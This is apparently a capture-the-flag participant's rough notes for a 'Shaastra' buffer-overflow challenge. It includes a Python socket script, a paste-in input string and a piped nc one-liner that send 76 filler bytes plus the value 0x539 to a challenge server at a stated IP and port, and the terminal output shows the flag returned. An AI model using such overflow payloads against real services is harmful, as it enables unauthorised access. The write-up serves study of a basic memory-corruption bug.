# Analyse a problem
import socket

payload = b'A' * 76 + bytes([0x39, 0x05, 0x00, 0x00]) + b'\n'

s = socket.create_connection(('34.100.195.217', 5001), timeout=10)
print(s.recv(4096).decode(errors='replace'))   # "Enter your username: "
s.sendall(payload)
print(s.recv(4096).decode(errors='replace'))   # should print the flag
s.close()


-->> python code to exploit nc against it

# remote login idea now

nc 34.100.195.217 5001
# then paste exactly 80 bytes before hitting enter:
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA9\x05\x00\x00

┌──(vasanthan㉿LAPTOP-BC3RRO3M)-[~/Shaastra]
└─$ nc 34.100.195.217 5001
Enter your username:???

Finding up of an username here

# python3 to find the flag in my terminal

┌──(vasanthan㉿LAPTOP-BC3RRO3M)-[~/Shaastra]
└─$ python3 -c "import sys; sys.stdout.buffer.write(b'A'*76 + bytes([0x39,0x05,0x00,0x00]) + b'\n')" | nc 34.100.195.217 5001
Enter your username: y0u'v3 g0t 1t ! Fl@g: Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}

[--Flag:Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}]
